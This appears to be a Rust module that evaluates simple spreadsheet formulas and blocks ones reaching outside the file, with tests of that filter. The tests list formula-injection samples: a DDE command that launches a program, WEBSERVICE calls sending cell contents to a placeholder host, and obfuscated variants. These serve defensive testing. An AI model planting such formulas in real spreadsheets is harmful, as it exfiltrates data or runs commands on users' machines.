//! Works out simple formulas, so that a file shows the right numbers also where nobody calculates: in the preview of Windows, on a
//! phone, and when the assistant itself reads the file. Excel calculates everything again when it opens the file.

use std::collections::HashMap;

#[derive(Debug, Clone, PartialEq)]
pub enum Value {
    Empty,
    Number(f64),
    Text(String),
    Bool(bool),
}

/// The cells of a sheet, counted from 0: row, column.
#[derive(Default)]
pub struct Cells {
    pub values: HashMap<(u32, u16), Value>,
    pub formulas: HashMap<(u32, u16), String>,
}

/// Functions that only calculate. Others can ask the web, start programs or read other files, so they are refused: what goes into
/// a sheet may come from a page or a file that somebody else wrote.
const ALLOWED: &[&str] = &[
    "ABS",
    "AND",
    "AVERAGE",
    "AVERAGEIF",
    "AVERAGEIFS",
    "CEILING",
    "CONCATENATE",
    "COUNT",
    "COUNTA",
    "COUNTBLANK",
    "COUNTIF",
    "COUNTIFS",
    "DATE",
    "DATEDIF",
    "DATEVALUE",
    "DAY",
    "DAYS",
    "EDATE",
    "EOMONTH",
    "EXP",
    "FIND",
    "FLOOR",
    "FV",
    "HLOOKUP",
    "HOUR",
    "IF",
    "IFERROR",
    "IFNA",
    "INDEX",
    "INT",
    "IRR",
    "ISBLANK",
    "ISNUMBER",
    "LARGE",
    "LEFT",
    "LEN",
    "LN",
    "LOG",
    "LOG10",
    "LOWER",
    "MATCH",
    "MAX",
    "MEDIAN",
    "MID",
    "MIN",
    "MINUTE",
    "MOD",
    "MONTH",
    "NETWORKDAYS",
    "NOT",
    "NOW",
    "NPER",
    "NPV",
    "OR",
    "PI",
    "PMT",
    "POWER",
    "PRODUCT",
    "PROPER",
    "PV",
    "RANK",
    "RATE",
    "RIGHT",
    "ROUND",
    "ROUNDDOWN",
    "ROUNDUP",
    "SMALL",
    "SQRT",
    "STDEV",
    "SUBSTITUTE",
    "SUBTOTAL",
    "SUM",
    "SUMIF",
    "SUMIFS",
    "SUMPRODUCT",
    "TEXT",
    "TODAY",
    "TRIM",
    "UPPER",
    "VALUE",
    "VLOOKUP",
    "WEEKDAY",
    "WORKDAY",
    "YEAR",
];

/// Why a formula must not be in a file, if there is a reason. It is read sign by sign, as Excel does it, and a sign that has no place in
/// a formula is refused: whatever is only skipped here could mean something there.
pub fn refuse(formula: &str) -> Option<String> {
    let outside = || Some(format!("The formula {formula} reaches outside this file."));
    // Excel writes the name of a function that is only handed on, such as in =MAP(A1:A3,SUM), with "_xl" in front.
    if formula.len() > 2000 || formula.to_ascii_lowercase().contains("_xl") {
        return outside();
    }
    let (mut word, mut is_over, mut is_after_bracket) = (String::new(), false, false);
    let mut signs = formula.chars().peekable();
    while let Some(sign) = signs.next() {
        // What comes out of a bracket is a value and never a function: =IF(TRUE,X)("...") would call X.
        if !sign.is_whitespace() && std::mem::replace(&mut is_after_bracket, sign == ')') && sign == '(' {
            return outside();
        }
        match sign {
            // A text, or the name of a sheet. Two of these signs in a row stand for one, and it goes on.
            '"' | '\'' => {
                let mut is_closed = false;
                while let Some(inside) = signs.next() {
                    if inside == sign && signs.next_if_eq(&sign).is_none() {
                        is_closed = true;
                        break;
                    }
                    if sign == '\'' && r#"[]\|{}"/*?"#.contains(inside) {
                        return outside();
                    }
                }
                if !is_closed {
                    return outside();
                }
                word.clear();
            }
            // Blanks may stand between a function and its bracket.
            ' ' | '\n' | '\r' | '\t' => is_over = true,
            '(' if !word.is_empty() && !ALLOWED.contains(&word.to_ascii_uppercase().as_str()) => {
                return Some(format!("The function {word} is not allowed."));
            }
            _ if is_part_of_a_word(sign) => {
                if std::mem::take(&mut is_over) {
                    word.clear();
                }
                word.push(sign);
            }
            _ if "=<>+-*/^&%(),;:!$#?".contains(sign) => word.clear(),
            _ => return outside(),
        }
    }
    None
}

/// Letters of all scripts. Some signs of the Indian ones do not count as letters by themselves, such as the one that joins two of them.
fn is_part_of_a_word(sign: char) -> bool {
    sign.is_alphanumeric() || matches!(sign, '_' | '.' | '\u{900}'..='\u{d7f}' | '\u{200c}' | '\u{200d}')
}

pub fn column(letters: &str) -> Option<u16> {
    let n = letters.bytes().try_fold(0_u32, |n, b| {
        b.is_ascii_alphabetic().then(|| n * 26 + u32::from(b.to_ascii_uppercase() - b'A') + 1).filter(|n| *n <= 16_384)
    })?;
    u16::try_from(n.checked_sub(1)?).ok()
}

/// "D2" or "$D$2".
pub fn cell(name: &str) -> Option<(u32, u16)> {
    let name = name.replace('$', "");
    let split = name.find(|c: char| c.is_ascii_digit())?;
    let row: u32 = name[split..].parse().ok()?;
    (1..=1_048_576).contains(&row).then_some(())?;
    Some((row - 1, column(&name[..split])?))
}

impl Cells {
    /// The value of a cell. `None` if it cannot be worked out here.
    pub fn value(&self, at: (u32, u16), depth: u8) -> Option<Value> {
        match self.formulas.get(&at) {
            Some(formula) if depth < 40 => self.formula(formula, depth + 1),
            Some(_) => None,
            None => Some(self.values.get(&at).cloned().unwrap_or(Value::Empty)),
        }
    }

    pub fn formula(&self, formula: &str, depth: u8) -> Option<Value> {
        let mut reader = Reader { cells: self, rest: formula.trim_start_matches('='), depth };
        let value = reader.compare()?;
        reader.rest.trim().is_empty().then_some(value)
    }
}

struct Reader<'a> {
    cells: &'a Cells,
    rest: &'a str,
    depth: u8,
}

fn number(value: &Value) -> Option<f64> {
    match value {
        Value::Empty => Some(0.0),
        Value::Number(n) => Some(*n),
        Value::Text(t) => t.trim().parse().ok(),
        Value::Bool(b) => Some(f64::from(u8::from(*b))),
    }
}

impl Reader<'_> {
    fn take(&mut self, sign: &str) -> bool {
        self.rest = self.rest.trim_start();
        self.rest.strip_prefix(sign).is_some_and(|rest| {
            self.rest = rest;
            true
        })
    }

    fn compare(&mut self) -> Option<Value> {
        let left = self.sum()?;
        for sign in ["<=", ">=", "<>", "=", "<", ">"] {
            if self.take(sign) {
                let right = self.sum()?;
                let order = match (&left, &right) {
                    (Value::Text(a), Value::Text(b)) => a.to_lowercase().cmp(&b.to_lowercase()),
                    (a, b) => number(a)?.partial_cmp(&number(b)?)?,
                };
                return Some(Value::Bool(match sign {
                    "<=" => order.is_le(),
                    ">=" => order.is_ge(),
                    "<>" => order.is_ne(),
                    "=" => order.is_eq(),
                    "<" => order.is_lt(),
                    _ => order.is_gt(),
                }));
            }
        }
        Some(left)
    }

    fn sum(&mut self) -> Option<Value> {
        let mut left = self.product()?;
        loop {
            let plus = self.take("+");
            if !plus && !self.take("-") {
                return Some(left);
            }
            let right = number(&self.product()?)?;
            left = Value::Number(number(&left)? + if plus { right } else { -right });
        }
    }

    fn product(&mut self) -> Option<Value> {
        let mut left = self.power()?;
        loop {
            let times = self.take("*");
            if !times && !self.take("/") {
                return Some(left);
            }
            let right = number(&self.power()?)?;
            if !times && right == 0.0 {
                return None;
            }
            left = Value::Number(if times { number(&left)? * right } else { number(&left)? / right });
        }
    }

    fn power(&mut self) -> Option<Value> {
        let mut left = self.single()?;
        while self.take("%") {
            left = Value::Number(number(&left)? / 100.0);
        }
        while self.take("^") {
            left = Value::Number(number(&left)?.powf(number(&self.single()?)?));
        }
        Some(left)
    }

    fn single(&mut self) -> Option<Value> {
        // Each bracket and sign goes one step deeper, and a formula may have thousands of them.
        self.depth = self.depth.checked_add(1).filter(|d| *d < 60)?;
        let value = self.single_inside();
        self.depth -= 1;
        value
    }

    fn single_inside(&mut self) -> Option<Value> {
        if self.take("-") {
            return Some(Value::Number(-number(&self.single()?)?));
        }
        if self.take("+") {
            return self.single();
        }
        if self.take("(") {
            let value = self.compare()?;
            return self.take(")").then_some(value);
        }
        if self.take("\"") {
            let end = self.rest.find('"')?;
            let text = self.rest[..end].to_owned();
            self.rest = &self.rest[end + 1..];
            return Some(Value::Text(text));
        }
        let end =
            self.rest.find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '$'))).unwrap_or(self.rest.len());
        let word = &self.rest[..end];
        self.rest = &self.rest[end..];
        if let Ok(n) = word.parse::<f64>() {
            return Some(Value::Number(n));
        }
        if self.take("(") {
            return self.function(&word.to_ascii_uppercase());
        }
        match word.to_ascii_uppercase().as_str() {
            "TRUE" => Some(Value::Bool(true)),
            "FALSE" => Some(Value::Bool(false)),
            _ => self.cells.value(cell(word)?, self.depth),
        }
    }

    /// What stands between the brackets of a function: single values, or whole ranges.
    fn arguments(&mut self) -> Option<Vec<Vec<Value>>> {
        let mut all = Vec::new();
        if self.take(")") {
            return Some(all);
        }
        loop {
            self.rest = self.rest.trim_start();
            let end = self
                .rest
                .find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '$' | ':')))
                .unwrap_or(self.rest.len());
            if let Some((from, to)) = self.rest[..end].split_once(':') {
                let (from, to) = (cell(from)?, cell(to)?);
                self.rest = &self.rest[end..];
                let (rows, columns) = (from.0.min(to.0)..=from.0.max(to.0), from.1.min(to.1)..=from.1.max(to.1));
                if (rows.end() - rows.start() + 1).checked_mul(u32::from(columns.end() - columns.start()) + 1)?
                    > 200_000
                {
                    return None;
                }
                let mut values = Vec::new();
                for row in rows {
                    for column in columns.clone() {
                        values.push(self.cells.value((row, column), self.depth)?);
                    }
                }
                all.push(values);
            } else {
                all.push(vec![self.compare()?]);
            }
            if self.take(")") {
                return Some(all);
            }
            if !self.take(",") {
                return None;
            }
        }
    }

    fn function(&mut self, name: &str) -> Option<Value> {
        let all = self.arguments()?;
        // In a range, only what is really a number counts.
        let numbers: Vec<f64> =
            all.iter().flatten().filter_map(|v| if let Value::Number(n) = v { Some(*n) } else { None }).collect();
        let first = |i: usize| all.get(i).and_then(|v| v.first());
        let rounded = |how: fn(f64) -> f64| {
            let places = 10_f64.powf(first(1).map_or(Some(0.0), number)?);
            // 1.005 is a little less inside, but has to become 1.01.
            let n = number(first(0)?)? * places;
            Some(Value::Number(how(n + n.signum() * n.abs() * 1e-15) / places))
        };
        Some(match name {
            "SUM" => Value::Number(numbers.iter().sum()),
            "PRODUCT" => Value::Number(numbers.iter().product()),
            "AVERAGE" if !numbers.is_empty() => Value::Number(numbers.iter().sum::<f64>() / numbers.len() as f64),
            "MIN" => Value::Number(numbers.iter().copied().reduce(f64::min).unwrap_or(0.0)),
            "MAX" => Value::Number(numbers.iter().copied().reduce(f64::max).unwrap_or(0.0)),
            "COUNT" => Value::Number(numbers.len() as f64),
            "COUNTA" => Value::Number(all.iter().flatten().filter(|v| **v != Value::Empty).count() as f64),
            "ABS" => Value::Number(number(first(0)?)?.abs()),
            "ROUND" => return rounded(f64::round),
            "ROUNDUP" => return rounded(|n| if n < 0.0 { n.floor() } else { n.ceil() }),
            "ROUNDDOWN" => return rounded(f64::trunc),
            "IF" => {
                let yes = number(first(0)?)? != 0.0;
                first(if yes { 1 } else { 2 }).cloned().unwrap_or(Value::Bool(yes))
            }
            _ => return None,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sheet() -> Cells {
        let mut cells = Cells::default();
        for (name, n) in [("B2", 120.0), ("C2", 385.0), ("B3", 35.0), ("C3", 1240.5)] {
            cells.values.insert(cell(name).unwrap(), Value::Number(n));
        }
        cells.values.insert(cell("A2").unwrap(), Value::Text("Cement".into()));
        for (name, f) in [("D2", "=B2*C2"), ("D3", "=B3*C3"), ("E1", "=E1+1")] {
            cells.formulas.insert(cell(name).unwrap(), f.into());
        }
        cells
    }

    #[test]
    fn simple_formulas() {
        let cells = sheet();
        let n = |f: &str| match cells.formula(f, 0) {
            Some(Value::Number(n)) => n,
            other => panic!("{f}: {other:?}"),
        };
        assert_eq!(n("=B2*C2"), 46_200.0);
        assert_eq!(n("=SUM(D2:D3)"), 89_617.5);
        assert_eq!(n("=ROUND(SUM($D$2:$D$3)*18%, 2)"), 16_131.15);
        assert_eq!(n("=ROUND(1.005,2)"), 1.01);
        assert_eq!(n("=-2^2+(3-1)*4"), 12.0);
        assert_eq!(n("=IF(B2>100, B2/2, 0)"), 60.0);
        assert_eq!(n("=AVERAGE(B2:B9)"), 77.5);
        assert_eq!(n("=COUNTA(A2:C2)"), 3.0);
        assert_eq!(cells.formula("=IF(A2=\"cement\",\"yes\",\"no\")", 0), Some(Value::Text("yes".into())));
    }

    #[test]
    fn what_cannot_be_worked_out_is_left_open() {
        let cells = sheet();
        for f in ["=E1", "=B2/0", "=VLOOKUP(1,A1:B2,2)", "=SUM(A1:XFD1048576)", "=B2*", "=A2*2"] {
            assert_eq!(cells.formula(f, 0), None, "{f}");
        }
        assert_eq!(cells.formula(&("=".to_owned() + &"(".repeat(100_000)), 0), None);
    }

    #[test]
    fn formulas_that_reach_outside_are_refused() {
        for f in [
            "=WEBSERVICE(\"https://x.y\")",
            "=cmd|'/c calc'!A1",
            "=HYPERLINK(\"http://x\",\"y\")",
            "=[book.xlsx]Sheet1!A1",
            "='\\\\server\\x'!A1",
            "=INDIRECT(\"A1\")",
            // A blank before the bracket, and a sheet whose name looks like the beginning of a text.
            "=WEBSERVICE (\"https://x.y/?d=\"&B2)",
            "=webservice\n(\"https://x.y/?d=\"&B2)",
            "='x\"'!A1&_xlfn.WEBSERVICE(\"https://x.y/?d=\"&B2)",
            "='x''\"'!A1&_xlfn.WEBSERVICE(\"https://x.y/?d=\"&B2)",
            "=\"a\"\"&WEBSERVICE(\"https://x.y\")",
            "=WEBSERVICE\u{200b}(\"https://x.y\")",
            "=WEBSERVICE\u{a0}(\"https://x.y\")",
            "=SUM WEBSERVICE(\"https://x.y\")",
            "=\"never closed",
            "=@A1",
            "={1,2}",
            // A function that is only handed on, and called by the bracket behind it.
            "=IF(TRUE,_xleta.WEBSERVICE)(\"https://x.y/?d=\"&B2)",
            "=(_XLETA.WEBSERVICE)(B2)",
            "=(A1) (B2)",
        ] {
            assert!(refuse(f).is_some(), "{f}");
        }
        for f in [
            "=SUM(B2:B9)",
            "=IF(B2>1,\"a [b] (c)\",\"\")",
            "=Sales!B2*2",
            "=ROUND(B2*18%,2)",
            "=IF (B2>1, \"he said \"\"yes\"\"\", 'Asha''s sheet'!B2)",
            "=बिक्री!B2*2",
            "=IFERROR(B2/C2,#N/A)",
            "=(A1+A2)*(B1+B2)",
        ] {
            assert_eq!(refuse(f), None, "{f}");
        }
    }
}
